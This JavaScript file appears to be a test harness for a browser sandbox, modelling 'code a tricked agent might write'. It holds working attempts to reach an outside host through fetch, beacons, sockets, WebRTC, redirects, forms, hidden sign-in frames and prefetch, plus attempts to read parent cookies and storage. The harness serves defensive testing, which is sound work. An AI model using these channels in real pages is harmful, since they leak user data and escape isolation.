// Code a tricked agent might write. Every request carries the harmless word CANARY.
const wait = (ms) => new Promise((ok) => setTimeout(ok, ms))
const quiet = async (f) => {
  try {
    return await f()
  } catch (e) {
    return `error: ${e.name}`
  }
}
const add = (doc, tag, props) => {
  const el = Object.assign(doc.createElement(tag), props)
  ;(doc.body ?? doc.documentElement).append(el)
  return el
}

const network = (w, to) => {
  quiet(() => w.fetch(`${to}/fetch?CANARY`, { mode: 'no-cors' }))
  quiet(() => w.navigator.sendBeacon(`${to}/beacon`, 'CANARY'))
  quiet(() => new w.WebSocket(`${to.replace('http', 'ws')}/socket?CANARY`))
}
const webrtc = async (w, to) => {
  const host = to.replace('http://', '')
  const pc = new w.RTCPeerConnection({ iceServers: [{ urls: `stun:${host}` }, { urls: `turn:${host}?transport=tcp`, username: 'CANARY', credential: 'x' }] })
  pc.createDataChannel('CANARY')
  await pc.setLocalDescription(await pc.createOffer())
  const [ip, port] = host.split(':')
  const other = new w.RTCPeerConnection()
  await other.setRemoteDescription(pc.localDescription)
  await other.setLocalDescription(await other.createAnswer())
  await pc.setRemoteDescription(other.localDescription)
  await pc.addIceCandidate({ candidate: `candidate:1 1 udp 2130706431 ${ip} ${port} typ host`, sdpMid: '0' })
}

window.attacks = {
  '1 fetch, beacon, socket': (to) => network(window, to),
  '2 image, style, font': (to) => {
    add(document, 'img', { src: `${to}/image?CANARY` })
    add(document, 'link', { rel: 'stylesheet', href: `${to}/style?CANARY` })
    quiet(() => new FontFace('x', `url(${to}/font?CANARY)`).load())
  },
  '3 frame goes away by script': (to) => void (location.href = `${to}/navigate?CANARY`),
  '3 frame goes away by refresh': (to) => void document.head.append(Object.assign(document.createElement('meta'), { httpEquiv: 'refresh', content: `0;url=${to}/refresh?CANARY` })),
  '4 whole tab goes away': (to) => quiet(() => void (window.top.location.href = `${to}/top?CANARY`)),
  '5 new window': (to) =>
    document.getElementById('go').addEventListener('click', () => {
      window.open(`${to}/window?CANARY`)
      add(document, 'a', { href: `${to}/link?CANARY`, target: '_blank' }).click()
    }),
  '6 form': (to) => add(document, 'form', { action: `${to}/form?CANARY`, method: 'post' }).submit(),
  '7 video call channel': (to) => quiet(() => webrtc(window, to)),
  '9 hidden sign-in frame': (to) => void add(document, 'iframe', { src: `${to}/authorize?prompt=none&CANARY`, hidden: true }),
  '11 early connection': (to) => {
    document.head.append(Object.assign(document.createElement('link'), { rel: 'preconnect', href: to }))
    document.head.append(Object.assign(document.createElement('link'), { rel: 'prefetch', href: `${to}/prefetch?CANARY` }))
  },
  '12 the same from a blank frame': async (to) => {
    const f = add(document, 'iframe', {})
    await wait(50)
    network(f.contentWindow, to)
    await quiet(() => webrtc(f.contentWindow, to))
  },
}

window.readParent = () => ({
  document: tryRead(() => window.parent.document.title),
  storage: tryRead(() => window.parent.localStorage.getItem('planted')),
  cookie: tryRead(() => window.parent.document.cookie),
  own: document.cookie,
})
function tryRead(f) {
  try {
    return String(f())
  } catch (e) {
    return `blocked: ${e.name}`
  }
}
window.ask = (path, body, type = 'application/json') =>
  fetch(path, { method: 'POST', headers: { 'content-type': type, authorization: 'Bearer stolen' }, body: typeof body === 'string' ? body : JSON.stringify(body) }).then(
    async (r) => ({ status: r.status, body: await r.text(), headers: [...r.headers.keys()] }),
    (e) => ({ status: 0, body: e.name, headers: [] }),
  )
window.worker = (app) =>
  Promise.all([
    quiet(() => navigator.serviceWorker.register('./attack.js').then(() => 'registered')),
    quiet(() => fetch(`${app}/__live/api/state?CANARY`, { credentials: 'include' }).then((r) => `read ${r.status}`)),
  ])
